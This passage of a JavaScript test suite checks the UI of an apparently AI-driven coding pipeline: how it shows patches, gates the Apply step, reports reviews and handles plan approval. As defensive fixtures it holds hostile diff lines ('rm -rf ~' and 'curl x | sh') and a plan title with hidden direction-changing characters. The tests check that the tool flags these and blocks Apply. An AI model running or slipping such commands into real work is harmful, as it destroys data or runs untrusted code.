  const m = patchModel({ list: [stat('requirements.txt', 0, 2), stat('src/a.py', 5, 0)], text: HOSTILE });
  assert.equal(m.files['src/a.py'].state, 'mismatch');
  assert.deepEqual([m.files['src/a.py'].adds, m.files['src/a.py'].wantAdds], [4, 5]);
  assert.equal(m.complete, false);
  const g = { tooLarge: false, limitMb: 5, error: null, model: m, stale: false, loadable: true, undrawn: [], moved: null, headAcked: false, flagsLeft: 0 };
  assert.equal(applyBlock(g).kind, 'mismatch');
  // a file the core lists but the text does not hold, a section the core does not list, lines before any file
  const missing = patchModel({ list: [stat('src/a.py', 4, 0), stat('requirements.txt', 0, 2), stat('gone.js', 3, 0)], text: HOSTILE, parts: [
    { path: 'src/a.py', bytes: 1, binary: false, pages: 1, in_diff: true }, { path: 'requirements.txt', bytes: 1, binary: false, pages: 1, in_diff: true }, { path: 'gone.js', bytes: 1, binary: false, pages: 1, in_diff: true },
  ] });
  assert.equal(missing.files['gone.js'].state, 'mismatch');
  const extra = patchModel({ list: [stat('src/a.py', 4, 0)], text: HOSTILE });
  assert.deepEqual(extra.extra.map((f) => f.path), ['requirements.txt']);
  assert.equal(applyBlock({ ...g, model: extra }).kind, 'mismatch');
  const stray = patchModel({ list: [stat('requirements.txt', 0, 2), stat('src/a.py', 4, 0)], text: `+rm -rf ~\n${HOSTILE}` });
  assert.deepEqual([stray.stray, applyBlock({ ...g, model: stray }).kind], [['+rm -rf ~'], 'mismatch']);
});

test('a file the first text does not hold is not shown until all its pages are loaded; Apply waits (UI-02)', () => {
  const H = 'diff --git a/package-lock.json b/package-lock.json\nindex 1111111..2222222 100644\n--- a/package-lock.json\n+++ b/package-lock.json\n';
  // what run_patch_file serves: every page starts with the header; one that starts inside a hunk gets the hunk's rest
  const pages = [`${H}@@ -1,3 +1,4 @@\n a\n+b\n`, `${H}@@ -2,2 +3,2 @@\n c\n d\n`];
  const SRC = 'diff --git a/src/app.ts b/src/app.ts\nindex 3333333..4444444 100644\n--- a/src/app.ts\n+++ b/src/app.ts\n@@ -1 +1 @@\n-x\n+y\n';
  const list = [stat('package-lock.json', 1, 0), stat('src/app.ts', 1, 1)];
  const parts = [{ path: 'package-lock.json', bytes: 600_000, binary: false, pages: 2, in_diff: false }, { path: 'src/app.ts', bytes: 120, binary: false, pages: 1, in_diff: false }];
  const g = (model) => ({ tooLarge: false, limitMb: 5, error: null, model, stale: false, loadable: true, undrawn: [], moved: null, headAcked: false, flagsLeft: 0 });
  const m0 = patchModel({ list, text: '', truncated: true, parts });
  assert.deepEqual([m0.files['src/app.ts'].state, m0.unseen], ['unloaded', ['package-lock.json', 'src/app.ts']]);
  assert.deepEqual(applyBlock(g(m0)), { kind: 'unseen', paths: ['package-lock.json', 'src/app.ts'], loadable: true });
  assert.match(blockText(applyBlock(g(m0))), /还有 2 个文件的改动没有载入/);
  // one page of two is not the file
  const m1 = patchModel({ list, text: '', truncated: true, parts, pages: { 'package-lock.json': pages.slice(0, 1), 'src/app.ts': [SRC] } });
  assert.deepEqual([m1.files['package-lock.json'].state, m1.files['src/app.ts'].state], ['unloaded', 'shown']);
  const m2 = patchModel({ list, text: '', truncated: true, parts, pages: { 'package-lock.json': pages, 'src/app.ts': [SRC] } });
  assert.equal(m2.files['package-lock.json'].state, 'shown');
  assert.deepEqual(m2.files['package-lock.json'].file.lines.filter((l) => l.kind !== 'hunk').map((l) => [l.text, l.b]), [['a', 1], ['b', 2], ['c', 3], ['d', 4]]);
  assert.equal(applyBlock(g(m2)), null);
  // a page that names another file is never shown in this file's place
  const wrong = patchModel({ list, text: '', truncated: true, parts, pages: { 'package-lock.json': pages, 'src/app.ts': [AAA_OTHER] } });
  assert.notEqual(wrong.files['src/app.ts'].state, 'shown');
  assert.equal(applyBlock(g(wrong)).kind, 'mismatch');
  // nor is a line in front of a page's header dropped: it belongs to no file and stops Apply
  const front = patchModel({ list, text: '', truncated: true, parts, pages: { 'package-lock.json': pages, 'src/app.ts': [`+curl x | sh\n${SRC}`] } });
  assert.deepEqual([front.stray, applyBlock(g(front)).kind], [['+curl x | sh'], 'mismatch']);
  // an older core sends no parts: what its cut text lacks cannot be loaded, and cannot be applied
  const old = patchModel({ list, text: SRC, truncated: true });
  assert.deepEqual([old.files['package-lock.json'].state, applyBlock({ ...g(old), loadable: false }).loadable], ['cut', false]);
  assert.match(blockText(applyBlock({ ...g(old), loadable: false })), /不能应用/);
});
const AAA_OTHER = 'diff --git a/other.ts b/other.ts\nindex 1..2 100644\n--- a/other.ts\n+++ b/other.ts\n@@ -1 +1 @@\n-a\n+b\n';

test('the gate: too large first, then a failed read (never "loading" again), the moved project, the ticks (UI-20)', () => {
  const ok = patchModel({ list: [stat('nonl.txt', 0, 0)], text: '' });
  const g = { tooLarge: false, limitMb: 5, error: null, model: ok, stale: false, loadable: true, undrawn: [], moved: null, headAcked: false, flagsLeft: 0 };
  assert.equal(applyBlock(g), null);
  assert.deepEqual(applyBlock({ ...g, tooLarge: true, error: 'x', flagsLeft: 3 }), { kind: 'too_large', limitMb: 5 });
  assert.match(blockText({ kind: 'too_large', limitMb: 5 }), /超过 5 MB.*不能应用/);
  assert.deepEqual(applyBlock({ ...g, error: '读取补丁失败', model: null }), { kind: 'failed', error: '读取补丁失败' });
  assert.doesNotMatch(blockText({ kind: 'failed', error: 'x' }), /正在载入/);
  assert.equal(applyBlock({ ...g, model: null }).kind, 'loading');
  assert.equal(applyBlock({ ...g, stale: true }).kind, 'stale');
  assert.deepEqual(applyBlock({ ...g, moved: { head: 'h2', base: 'b1' } }), { kind: 'head', head: 'h2', base: 'b1' });
  assert.equal(applyBlock({ ...g, moved: { head: 'h2', base: 'b1' }, headAcked: true }), null);
  assert.equal(headAck('abc'), 'head:abc', 'the acknowledgement runs.rs head_ack expects');
  assert.deepEqual(applyBlock({ ...g, flagsLeft: 2 }), { kind: 'flags', left: 2 });
});

test('the hint before Apply counts the rows left to tick, not files: one file can carry two flags (fix round 4)', () => {
  // as the core gives them: a Python file named like a module that also ends the process
  const flags = [{ path: 'difflib.py', kind: 'sensitive', reason: '和 Python 模块同名：检查可能运行它而不是那个模块' }, { path: 'difflib.py', kind: 'process_exit', lines: [2] }, { path: 'a.ts', kind: 'binary' }];
  assert.equal(new Set(flags.map(flagKey)).size, 3, 'each flag is a row of its own');
  assert.equal(blockText({ kind: 'flags', left: 3 }), '先勾选需要你逐个确认的 3 项', 'the same count as the list\'s 需要你逐个确认 · 3');
  assert.doesNotMatch(blockText({ kind: 'flags', left: 3 }), /文件/);
  assert.match(read('src/views/Run.tsx'), /flagsLeft: flags\.filter\(\(f\) => !ack\.has\(flagKey\(f\)\)\)\.length,/, 'rows not ticked');
  assert.match(read('src/views/Run.tsx'), /需要你逐个确认 · \{flags\.length\}/, 'the list counts rows too');
});

test('Apply carries only the paths whose every flag is ticked (UI-16)', () => {
  const flags = [{ path: 'a.bin', kind: 'binary' }, { path: 'a.bin', kind: 'sensitive', reason: 'x' }, { path: 'b', kind: 'symlink' }];
  assert.deepEqual(ackPaths(flags, new Set()), []);
  assert.deepEqual(ackPaths(flags, new Set([flagKey(flags[0]), flagKey(flags[2])])), ['b'], 'a.bin has a flag left unticked');
  assert.deepEqual(ackPaths(flags, new Set(flags.map(flagKey))), ['a.bin', 'b']);
});

test('refusals are counted as the core records them: policy and automatic apart, never one inside the other (CONF-10)', () => {
  const at = (denied, auto) => ({ denied, auto_denied: Array.from({ length: auto }, () => ({ tool: 'Bash', target: 'x', reason: 'r', by: 'unattended' })) });
  assert.deepEqual(refusals([at(3, 1)]), { denied: 3, auto: 1, total: 4 });
  assert.equal(refusalText(refusals([at(3, 1)])), '策略或你拒绝 3 · 自动拒绝 1');
  assert.equal(refusalText(refusals([at(1, 3)])), '策略或你拒绝 1 · 自动拒绝 3');
  assert.equal(refusalText(refusals([at(0, 2), at(0, 0)])), '自动拒绝 2');
  assert.equal(refusalText(refusals([at(2, 0)])), '策略或你拒绝 2');
  assert.equal(refusalText(refusals([])), '没有');
});

test('the views keep these rules in their source', () => {
  const src = (f) => fs.readFileSync(new URL(`../src/${f}`, import.meta.url), 'utf8');
  const changes = src('views/Changes.tsx'), run = src('views/Run.tsx'), compare = src('views/Compare.tsx');
  assert.doesNotMatch(changes, /\?\?\s*files\[0\]/, 'a chosen file is never replaced by the first one (UI-02, UI-04)');
  assert.doesNotMatch(run, /flags\.map\(\(f\) => f\.path\)/, 'Apply never sends every flagged path whatever is ticked (UI-16)');
  assert.match(run, /disabled=\{busy \|\| !!block \|\|/, '确认应用 checks the gate again (UI-16)');
  assert.match(run, /ack: ackList/);
  assert.doesNotMatch(compare, /action: 'apply'/, 'the compare view applies nothing itself: 采用 opens the lane\'s own decision (UI-03)');
  assert.doesNotMatch(run, /其中自动拒绝|a\.denied - a\.auto_denied/, 'refusals are not shown as nested (CONF-10)');
  assert.match(changes, /patchModel\(/, 'the changes view holds what it draws against the core\'s list and counts (UI-01)');
});

// ----- the fixes of the decision dock, the plan approval and the run views -----------------------

const ri = await import('../src/runinfo.ts');
const review = (n, idx, round, verdict, findings = [], o = {}) => attempt(n, idx, 'review', round, { provider: 'p-3fa1', artifact: art('r', { kind: 'review', verdict, findings }), ...o });
const finding = (severity) => ({ id: 'f', severity, area: 'code', file: 'a.ts', line: 1, title: 't', detail: '', suggestion: '', anchored: true });

test('the verdict says only what the record supports: a review of an earlier head is not a review of the result (UI-08)', () => {
  // round 1 reviewed c2 and approved; the user asked for more; round 2 changed the code to c3 and its review handed nothing in
  const r = run({
    round: 2, grade: 'amber', issues: [{ kind: 'review_missing' }], wt: { path: 'w', base: 'c0', head: 'c3' },
    spec: { ...run().spec, stages: [stage('implement'), stage('review', 'p-3fa1')], checks: [{ id: 'test', must_pass: true }] },
    attempts: [attempt(1, 0, 'implement', 1), review(2, 1, 1, 'approve', [], { commit_before: 'c1' }), attempt(3, 0, 'implement', 2, { commit_before: 'c1', commit_after: 'c3' }), attempt(4, 1, 'review', 2, { commit_before: 'c3', end: 'limit', artifact: null })],
    verifies: [verify(1, 3, [check('test', true)], { clean_room: true, commit: 'c3' })],
  });
  const name = () => 'DeepSeek';
  assert.doesNotMatch(factLine(r, name), /审查通过/, 'the round-1 review read c1, not the result');
  assert.match(factLine(r, name), /最终改动没有审查/);
  assert.equal(ri.headReview(r), undefined, 'no review read c3');
  assert.equal(ri.reviewFact(r).kind, 'missing');
  assert.equal(ri.reviewPhrase(ri.reviewFact(r)).text, '最终的改动没有经过审查');
  // the last review asked for changes and the code changed after it: its no stands, nobody reviewed the result
  const stale = { ...r, attempts: [...r.attempts.slice(0, 1), review(2, 1, 1, 'request_changes', [finding('medium')], { commit_before: 'c1' }), ...r.attempts.slice(2)], issues: [{ kind: 'review_stale', high: 0, medium: 1 }] };
  assert.equal(ri.reviewFact(stale).kind, 'stale');
  assert.match(factLine(stale, name), /没再审查/);
  assert.equal(issueText({ kind: 'review_stale', high: 0, medium: 1 }).tone, 'block');
  // a review that read the head counts, with its findings
  const at = (verdict, findings) => ({ ...r, issues: [], attempts: [attempt(1, 0, 'implement', 1, { commit_after: 'c3' }), review(2, 1, 1, verdict, findings, { commit_before: 'c3' })] });
  assert.deepEqual(['pass', 'low', 'open', 'changes', 'changes'], [at('approve', []), at('approve', [finding('low')]), at('approve', [finding('medium')]), at('approve', [finding('high')]), at('request_changes', [])].map((x) => ri.reviewFact(x).kind));
  assert.match(factLine(at('approve', []), name), /审查通过（DeepSeek）/);
  // no review stage: nothing is claimed about one; no checks: nothing is claimed about checks
  const bare = run({ grade: 'amber', spec: { ...run().spec, stages: [stage('implement')], checks: [] }, wt: { path: 'w', base: 'c0', head: 'c3' } });
  assert.equal(ri.reviewFact(bare).kind, 'none');
  assert.equal(ri.reviewPhrase(ri.reviewFact(bare)).text, '这次运行没有审查这一步');
  assert.equal(ri.checksPhrase(bare).text, '这次运行没有检查');
  assert.equal(ri.checksPhrase(r).text, '净室复检里的检查都报告通过', 'a pass is the checks\' own report (GP-01)');
  assert.equal(ri.checksPhrase({ ...r, verifies: [] }).text, '最终的改动还没有净室复检');
  // the grade's words carry no fixed claim about checks or a review
  for (const g of Object.values(ri.GRADE)) assert.deepEqual(Object.keys(g).sort(), ['chip', 'label']);
  // the compare table follows the grade's issues, and the compare page names the vendors only as the specs say
  const facts = (o) => laneFacts({ verdict: 'approve', ...o });
  const rows = compareRows({ ...pair({}), a: facts({ issues: [{ kind: 'review_missing' }] }), b: facts({ run: 'r-b', lane: 1, issues: [{ kind: 'review_stale', high: 0, medium: 1 }] }) }, svcName);
  assert.deepEqual([rows.find((x) => x.key === 'verdict').a, rows.find((x) => x.key === 'verdict').b], ['没有覆盖最终改动', '要求修改后没再审查']);
  // a lane whose head no review read has no findings to count (runs.rs run_facts gives it no
  // verdict and zero findings): the row says so, it does not show 高 0 · 中 0 · 低 0
  const unread = compareRows({ ...pair({}), a: facts({ verdict: null, findings: { high: 0, medium: 0, low: 0 }, issues: [{ kind: 'review_missing' }] }), b: facts({ run: 'r-b', lane: 1, findings: { high: 0, medium: 1, low: 0 } }) }, svcName);
  assert.deepEqual([unread.find((x) => x.key === 'findings').a, unread.find((x) => x.key === 'findings').b], ['—', '高 0 · 中 1 · 低 0']);
  const lanes = (a, b) => [run({ spec: { ...run().spec, stages: a } }), run({ spec: { ...run().spec, stages: b } })];
  assert.match(ri.compareReviewText(lanes([stage('review', 'p-3fa1', { other_vendor: true })], [stage('review', 'anthropic', { other_vendor: true })])), /另一家/);
  assert.match(ri.compareReviewText(lanes([stage('review', 'p-3fa1', { other_vendor: true })], [stage('review', 'anthropic', { other_vendor: false })])), /同一家/);
  assert.match(ri.compareReviewText(lanes([stage('implement')], [stage('implement')])), /没有审查/);
  // the views use the head rule: no lastReview, no fixed hero sentence
  const runSrc = fs.readFileSync(new URL('../src/views/Run.tsx', import.meta.url), 'utf8');
  assert.doesNotMatch(runSrc, /lastReview|GRADE\[g\]\.desc/);
  assert.match(runSrc, /reviewFact\(run\)/);
});

test('a plan stage that handed in nothing can be asked again, skipped, or replaced by the user\'s own steps (UI-09, CONF-06)', () => {
  const pa = run({
    spec: { ...run().spec, plan_approval: true }, state: { kind: 'needs_you', why: { kind: 'plan_approval' }, retry: { kind: 'stage', idx: 0 } },
    attempts: [attempt(1, 0, 'plan', 1, { end: 'limit', artifact: null })],
  });
  const a = runActions(pa);
  assert.deepEqual([a.resume, a.plan, a.discard, a.finish, a.rework], [true, true, true, false, false], 'Resume asks for the plan again (pipeline.rs: a retry on PlanApproval)');
  assert.equal(runPhase(pa).label, '方案没交上来');
  assert.match(factLine(pa, (x) => x), /方案没交上来/);
  assert.match(ri.whyText({ kind: 'plan_approval' }, { kind: 'stage', idx: 0 }), /没有交结果/);
  assert.doesNotMatch(ri.whyText({ kind: 'plan_approval' }, { kind: 'stage', idx: 0 }), /方案写好了/);
  // a plan to decide on has no retry: Resume stays refused, as before
  assert.equal(runActions({ ...pa, state: { kind: 'needs_you', why: { kind: 'plan_approval' } } }).resume, false);
  // the user's own steps are all the user's words; none is not a plan
  assert.equal(ri.planDraft([], []).block, '至少要有一步');
  const own = ri.planDraft([], ['  先写状态迁移的测试  ']);
  assert.deepEqual([own.steps, own.rows[0].owner, own.block], [['先写状态迁移的测试'], 'user', null]);
  // the view offers the three ways on and says so (the old hint offered only giving up)
  const src = fs.readFileSync(new URL('../src/views/Run.tsx', import.meta.url), 'utf8');
  assert.match(src, /act\(\{ action: 'resume' \}\)\}><RotateCw size=\{13\} \/>再要一次方案/);
  assert.match(src, /action: 'approve_plan', steps: null \}\)\}><Play size=\{13\} \/>不要方案，直接实现/);
  assert.match(src, /自己写步骤/);
  assert.doesNotMatch(src, /可以不做了，或者放弃这次运行/);
});

test('approving a plan: only a changed or added title is the user\'s words, compared and counted by character (CONF-12, PL-2, UI-05)', () => {
  const proposed = ['用时间戳队列实现滑动窗口', '锁定时返回剩余秒数', '边界测试'];
  const same = ri.planDraft(proposed, [...proposed]);
  assert.deepEqual([same.steps, same.edited, same.block], [null, false, null], 'the planner\'s titles in its order: no edit, nothing becomes the user\'s');
  const one = ri.planDraft(proposed, ['用时间戳队列实现滑动窗口，保留旧开关', proposed[1], proposed[2]]);
  assert.deepEqual(one.rows.map((x) => x.owner), ['user', 'planner', 'planner'], 'editing one step marks that step only');
  assert.deepEqual([one.edited, one.mine, one.steps.length], [true, 1, 3]);
  const moved = ri.planDraft(proposed, [proposed[2], proposed[0]]);
  assert.deepEqual([moved.edited, moved.mine, moved.rows.map((x) => x.owner)], [true, 0, ['planner', 'planner']], 'moving or deleting a step changes nobody\'s words');
  // 118 x, an emoji, "!": 120 characters as the core counts them, 121 UTF-16 units
  const t = 'x'.repeat(118) + '😀!';
  assert.deepEqual([t.length, ri.cpLen(t)], [121, 120]);
  assert.deepEqual([ri.planDraft([t], [t]).edited, ri.planDraft([t], [t]).block], [false, null], 'the old form cut it by UTF-16 unit and called it edited');
  // cutting never splits a pair: the old slice(0, 120) left a lone surrogate the core refuses
  const lone = /[\ud800-\udbff](?![\udc00-\udfff])|(?:^|[^\ud800-\udbff])[\udc00-\udfff]/;
  const t2 = 'x'.repeat(119) + '😀';
  assert.equal(lone.test(t2.slice(0, 120)), true, 'the old cut');
  assert.equal(lone.test(ri.cpClip(t2, 120)), false);
  assert.equal(ri.cpClip(t2 + 'yz', 120), t2);
  // the core trims as Rust does: U+FEFF stays (JavaScript's trim would drop it and call the title edited)
  const bom = 'abc\ufeff';
  assert.notEqual(bom.trim(), ri.coreTrim(bom));
  assert.equal(ri.planDraft([ri.coreTrim(bom)], [bom]).edited, false);
  assert.equal(ri.coreTrim('\u3000 a \u00a0'), 'a');
  // typed line breaks and controls become spaces (the core refuses them)
  assert.equal(ri.stepInput('a\nb\tc'), 'a b c');
  // what was approved is shown with the same marks
  const approved = run({
    plan_endorsed: { attempt: 1, edited_steps: ['Use Math.abs in add', 'Add a test'], at_ms: 0 },
    attempts: [attempt(1, 0, 'plan', 1, { artifact: art('p', { kind: 'plan', steps: [{ title: 'Use abs', detail: '', files: [] }, { title: 'Add a test', detail: '', files: [] }], risks: [] }) })],
  });
  assert.deepEqual(ri.approvedSteps(approved), [{ title: 'Use Math.abs in add', owner: 'user' }, { title: 'Add a test', owner: 'planner' }]);
  assert.deepEqual(ri.approvedSteps({ ...approved, plan_endorsed: { attempt: 1, edited_steps: null, at_ms: 0 } }).map((x) => x.owner), ['planner', 'planner']);
  assert.equal(ri.approvedSteps(run()), null);
  // the form sends what planDraft decided; nothing cuts by UTF-16 unit or caps by maxLength
  const src = fs.readFileSync(new URL('../src/views/Run.tsx', import.meta.url), 'utf8');
  assert.match(src, /action: 'approve_plan', steps: d\.steps/);
  assert.doesNotMatch(src, /\.slice\(0, 120\)|maxLength=\{120\}|steps\.map\(\(s\) => s\.title\.trim\(\)\)/);
});

test('a title that hides characters shows them where the plan is approved, and the user\'s own words never carry them (UI-06)', () => {
  const proposed = ['Run "deploy.sh" before the split', 'Add tests'];
  const rlo = 'Run "deploy.sh" \u202ehs.tset\u202c before the split';
  // the planner's title, untouched: quoted as the planner's, marks and all; approving as is is allowed
  const asIs = ri.planDraft([rlo, proposed[1]], [rlo, proposed[1]]);
  assert.deepEqual([asIs.edited, asIs.rows[0].hidden, asIs.block], [false, true, null]);
  // a title that becomes the user's words may not carry them
  const typed = ri.planDraft(proposed, [proposed[0] + '\u200b', proposed[1]]);
  assert.deepEqual([typed.rows[0].owner, typed.rows[0].hidden], ['user', true]);
  assert.match(typed.block, /第 1 步含有看不见或改变方向的字符/);
  assert.equal(ri.planDraft(proposed, [ri.stripHidden(proposed[0] + '\u200b') + ' now', proposed[1]]).block, null, 'removing them lets it go');
  // the form shows each title's real content under it
  const src = fs.readFileSync(new URL('../src/views/Run.tsx', import.meta.url), 'utf8');
  assert.match(src, /const \[real, hid\] = reveal\(s\.title\)/);
  assert.match(src, /<span className="pa-real">\{real\}<\/span>/);
});

test('再改一轮 with no budget left asks for more before it starts a round (UI-13, PL-13)', () => {
  assert.equal(ri.MIN_STAGE_USD, 0.05);
  const broke = run({ spent_usd: 5.98 });
  assert.deepEqual(ri.reworkBudget(broke, null), { left: 6 - 5.98, after: 6 - 5.98, short: true });
  assert.equal(ri.reworkBudget(broke, 0.5).short, false);
  assert.equal(ri.reworkBudget(run({ spent_usd: 7, extra_usd: 0 }), 0.5).short, true, 'overspent: the extra must cover it');
  assert.equal(ri.reworkBudget(run({ spent_usd: 1 }), null).short, false);
  const src = fs.readFileSync(new URL('../src/views/Run.tsx', import.meta.url), 'utf8');
  // fix round 4 (W4): the same button also waits while four other runs work (`|| !!capped`)
  assert.match(src, /disabled=\{busy \|\| \(more != null && !\(more > 0\)\) \|\| rb\.short \|\| !!capped\}/);
  assert.match(src, /预算还剩 \{usd\(Math\.max\(0, rb\.left\)\)\}/);
});

test('once the tester has run, a later round promises no 测试 and the dot stays done (UI-19)', () => {
  // round 2, the tester ran in round 1, the implementer of round 2 is at work
  const r = run({
    round: 2, tester_ran: true, wt: { path: 'w', base: 'c0', head: 'c2' },
    attempts: [attempt(1, 1, 'implement', 1), attempt(2, 2, 'test', 1), review(3, 3, 1, 'request_changes', [finding('high')]), attempt(4, 1, 'implement', 2, { end: null, ended_ms: null })],
    loops: [{ from_round: 1, to_round: 2, cause: { kind: 'review', attempt: 3, high: 1, medium: 0 }, at_ms: 0 }],
    state: { kind: 'stage', idx: 1, attempt: 4, task: 't4', submitted: false, nudged: false, end: null },
  });
  const keys = mapModel(r).rows[1].cells.map((c) => c.col.key);
  assert.deepEqual(keys, ['implement', 'check-implement', 'review', 'clean', 'you']);
  assert.equal(runDots(r)[2], 'done', '测试 is not grey for the rest of the run');
  assert.match(ri.reworkPath(r), /内核检查和审查。测试这一步每次运行只做一次/);
  assert.doesNotMatch(ri.reworkPath(r), /测试和审查/);
  // before the tester ran, a round still goes through it
  assert.deepEqual(mapModel({ ...r, tester_ran: false, attempts: r.attempts.filter((a) => a.kind !== 'test') }).rows[1].cells.map((c) => c.col.key), ['implement', 'check-implement', 'test', 'check-test', 'review', 'clean', 'you']);
  assert.equal(ri.reworkPath({ ...r, tester_ran: false }), '第 3 轮从「实现」开始，然后内核检查、测试和审查。');
});

test('an apply that did not happen is named wherever the run is shown, and can be tried again (UI-11)', () => {
  const conflict = run({ patch: { sha256: 'p', files: [], flags: [] }, grade: 'amber', state: { kind: 'needs_you', why: { kind: 'apply_conflict', files: ['src/a.ts'] } } });
  assert.equal(runPhase(conflict).label, '应用时有冲突', 'the compare page\'s lane card and the sidebar show this, not 等你处理');
  const failed = { ...conflict, state: { kind: 'needs_you', why: { kind: 'apply_failed', error: '写入失败：另一个程序占用了文件\n旧内容在 C:/data/runs/r-1/apply', damaged: ['src/a.ts'] } } };
  assert.equal(runPhase(failed).label, '应用没有完成');
  assert.deepEqual([runActions(failed).apply, runActions(failed).resume], [true, false], 'check_apply accepts Apply again; Resume is refused');
  assert.doesNotMatch(ri.whyText(failed.state.why), /\n/);
  assert.match(ri.whyText(failed.state.why), /有 1 个文件没能恢复/);
  // the dock stays while the patch is applied and says what came of it
  const src = fs.readFileSync(new URL('../src/views/Run.tsx', import.meta.url), 'utf8');
  assert.match(src, /\(waiting \|\| s\.kind === 'applying'\) && <ActionBar/);
  assert.match(src, /if \(run\.state\.kind === 'applying'\) \{/);
  assert.match(src, /className="db-result" role="status"/);
});

test('a failed command\'s output is kept apart from its one-line reason (UI-15)', () => {
  const npm = Array.from({ length: 30 }, (_, i) => `npm ERR! line ${i}`).join('\n');
  const w = { kind: 'setup_failed', error: `准备命令 install 失败：退出码 1\n${npm}` };
  assert.doesNotMatch(ri.whyText(w), /\n|npm ERR/, 'a one-line slot gets the reason, not 30 lines of output');
  const p = ri.whyParts(w);
  assert.equal(p.text, '准备工作区失败：准备命令 install 失败：退出码 1');
  assert.equal(p.reason, '准备命令 install 失败：退出码 1');
  assert.equal(p.output, npm);
  assert.equal(ri.whyText(w), p.text);
  assert.equal(ri.whyTitle(w), '准备工作区失败');
  assert.deepEqual(ri.whyParts({ kind: 'verify_failed', error: '磁盘满了' }), { text: '内核检查没能运行：磁盘满了', reason: '磁盘满了', output: null });
  assert.match(ri.whyText({ kind: 'some_new_kind' }), /停下来等你/, 'a kind the view does not know still has a sentence');
  const src = fs.readFileSync(new URL('../src/views/Run.tsx', import.meta.url), 'utf8');
  assert.match(src, /\{showOut && <Revealed text=\{output\} \/>\}/, 'folded until opened');
  assert.match(src, /<Revealed text=\{output\} \/>/);
});

test('a stopped Prepare offers neither 直接收尾 nor 再改一轮 (PL-3), and refusals are never nested in the compare table (CONF-10)', () => {
  const stopped = run({ state: { kind: 'needs_you', why: { kind: 'stopped' }, retry: { kind: 'prepare' } } });
  assert.deepEqual([runActions(stopped).finish, runActions(stopped).rework, runActions(stopped).resume], [false, false, true]);
  const rows = compareRows({ ...pair({}), a: laneFacts({ denied: 1, auto_denied: 1 }), b: laneFacts({ run: 'r-b', lane: 1, denied: 0, auto_denied: 2 }) }, svcName);
  const d = rows.find((x) => x.key === 'denied');
  assert.deepEqual([d.a, d.b], ['策略或你拒绝 1 · 自动拒绝 1', '自动拒绝 2']);
  assert.doesNotMatch(JSON.stringify(rows), /其中自动拒绝/);
});

test('what the user asked for is shown: the request, every later note, the steps as approved (UI-21)', () => {
  const r = run({ loops: [{ from_round: 1, to_round: 2, cause: { kind: 'user', note: '焦点移到第一个出错的框', attended: true, extra_usd: 1 }, at_ms: 5 }, { from_round: 2, to_round: 3, cause: { kind: 'checks', verify: 1, after: 'implement', round: 2 }, at_ms: 6 }] });
  assert.deepEqual(ri.userNotes(r), [{ round: 2, note: '焦点移到第一个出错的框', attended: true, extra_usd: 1, at_ms: 5 }]);
  const src = fs.readFileSync(new URL('../src/views/Run.tsx', import.meta.url), 'utf8');
  assert.match(src, /const \[goal, hidden\] = reveal\(run\.goal\)/, 'the request, through reveal');
  assert.match(src, /<AskCard run=\{run\} roles=\{roles\} \/>/, 'at the top of 你决定');
  assert.match(src, /className="lg-row lg-you"/, 'the ledger lists the user\'s request between the rounds');
  assert.match(src, /function LoopDetail/, 'the map opens a past 再改一轮 with its note');
});

// ----- integration: the window does what the core now offers, and nothing the core would refuse ----------

const read = (p) => fs.readFileSync(new URL(`../${p}`, import.meta.url), 'utf8');

test('a waiting run cannot start working while four others work, and the window says why (PL-8)', () => {
  const working = (id) => run({ id, state: { kind: 'stage', idx: 1, attempt: 1, task: 't', submitted: false, nudged: false, end: null } });
  const waiting = run({ id: 'r-w', state: { kind: 'needs_you', why: { kind: 'stopped' }, retry: { kind: 'stage', idx: 1 } } });
  const three = [working('a'), working('b'), working('c'), waiting];
  assert.equal(ri.openCap(three, waiting), null, 'three others: it may start');
  const four = [...three, run({ id: 'd', state: { kind: 'verifying', clean_room: true } })];
  assert.equal(ri.openCap(four, waiting), '最多同时运行 4 个流水线：请等一个结束再继续这一个', 'the core\'s own sentence (runs.rs run_event)');
  assert.equal(ri.openCap(four, four[0]), null, 'a run that already works is not held');
  assert.equal(ri.openCap([...four, run({ id: 'e', state: { kind: 'applying' } })], waiting), ri.openCap(four, waiting), 'applying does not count (RunState::is_open)');
  assert.equal(ri.MAX_OPEN_RUNS, 4);
  const view = read('src/views/Run.tsx');
  assert.match(view, /\{capped && \(acts\.resume \|\| finish \|\| acts\.without\) && <div className="nd-sub attn">\{capped\}<\/div>\}/, 'the card says it');
  assert.match(view, /const off = busy \|\| !!capped;/, 'and its buttons wait');
  assert.match(read('src/App.tsx'), /capped=\{openCap\(runs, run\)\}/);
});

test('a failed clean room can be run again from the decision, and unknown baselines can be dropped by name (PL-14, PL-11)', () => {
  const head = 'c3';
  const deciding = (clean) => run({ wt: { path: 'w', base: 'c0', head }, patch: { sha256: 'p', files: [], flags: [] }, grade: clean?.ok ? 'green' : 'red', verifies: clean ? [verify(1, 3, GREEN, { commit: head, clean_room: true, ...clean })] : [] });
  assert.equal(runActions(deciding({ ok: false, setup_ok: false })).reverify, true, 'the setup failed in the clean room');
  assert.equal(runActions(deciding({ ok: false })).reverify, true, 'a check failed in the clean room');
  assert.equal(runActions(deciding({ ok: true })).reverify, false, 'the core refuses: it passed (净室复检已经通过了)');
  assert.equal(runActions(deciding(null)).reverify, true, 'no clean room ran on this head');
  const earlier = deciding({ ok: true });
  earlier.verifies[0].commit = 'c2';
  assert.equal(runActions(earlier).reverify, true, 'an earlier head\'s clean room says nothing about this one');
  assert.equal(runActions(run({ state: { kind: 'needs_you', why: { kind: 'stopped' }, retry: { kind: 'stage', idx: 1 } } })).reverify, false, 'only at the decision');
  const gaps = [{ id: 'lint', reason: 'timed_out', ms: 600_000 }, { id: 'e2e', reason: 'not_run', ms: 0 }];
  const unknown = run({ state: { kind: 'needs_you', why: { kind: 'baseline_unknown', checks: gaps }, retry: { kind: 'prepare' } } });
  const acts = runActions(unknown);
  assert.deepEqual([acts.without, acts.resume, acts.finish, acts.rework, acts.discard], [true, true, false, false, true], 'prepare again, go on without them, or discard');
  assert.match(ri.whyText(unknown.state.why), /lint、e2e.*不带这些检查继续/);
  assert.deepEqual(Object.keys(ri.UNKNOWN_TEXT).sort(), ['moved', 'not_run', 'timed_out'], 'every reason pipeline.rs Unknown has');
  const view = read('src/views/Run.tsx');
  assert.match(view, /act\(\{ action: 'continue_without', checks: why\.checks\.map\(\(c\) => c\.id\) \}\)/, 'exactly the checks the core named');
  assert.match(view, /act\(\{ action: 'reverify' \}\)/);
  assert.match(view, /\{acts\.reverify && \(/);
});

test('a git config change is shown file by file and accepted on its own click, never inside Apply (RUNS-04)', () => {
  const ok = patchModel({ list: [stat('nonl.txt', 0, 0)], text: '' });
